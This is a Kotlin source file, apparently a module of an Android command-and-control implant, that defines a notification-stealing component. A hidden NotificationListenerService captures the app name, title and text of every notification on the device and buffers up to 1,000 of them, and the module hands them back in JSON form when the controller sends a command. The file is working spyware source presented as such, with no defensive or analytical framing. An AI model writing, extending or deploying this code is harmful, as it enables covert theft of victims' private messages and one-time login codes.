package com.c2.implant.modules

import android.content.Context
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject
import java.util.concurrent.ConcurrentLinkedQueue

class NotificationModule : Module {
    override val name = "notifications"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val limit = J.int(args, "limit") ?: 100
        val list = mutableListOf<kotlinx.serialization.json.JsonElement>()
        while (Listener.buffer.isNotEmpty() && list.size < limit) {
            val n = Listener.buffer.poll() ?: break
            list.add(
                J.obj()
                    .put("package", n.first)
                    .put("title", n.second)
                    .put("text", n.third)
                    .build()
            )
        }
        return J.obj()
            .put("status", "ok")
            .put("count", list.size)
            .putArray("notifications", list)
            .build()
    }

    class Listener : NotificationListenerService() {
        override fun onNotificationPosted(sbn: StatusBarNotification) {
            try {
                val extras = sbn.notification.extras
                val title = extras.getString("android.title") ?: ""
                val text = extras.getCharSequence("android.text")?.toString() ?: ""
                buffer.add(Triple(sbn.packageName ?: "", title, text))
                while (buffer.size > 1000) buffer.poll()
            } catch (_: Throwable) {}
        }

        companion object {
            val buffer = ConcurrentLinkedQueue<Triple<String, String, String>>()
        }
    }
}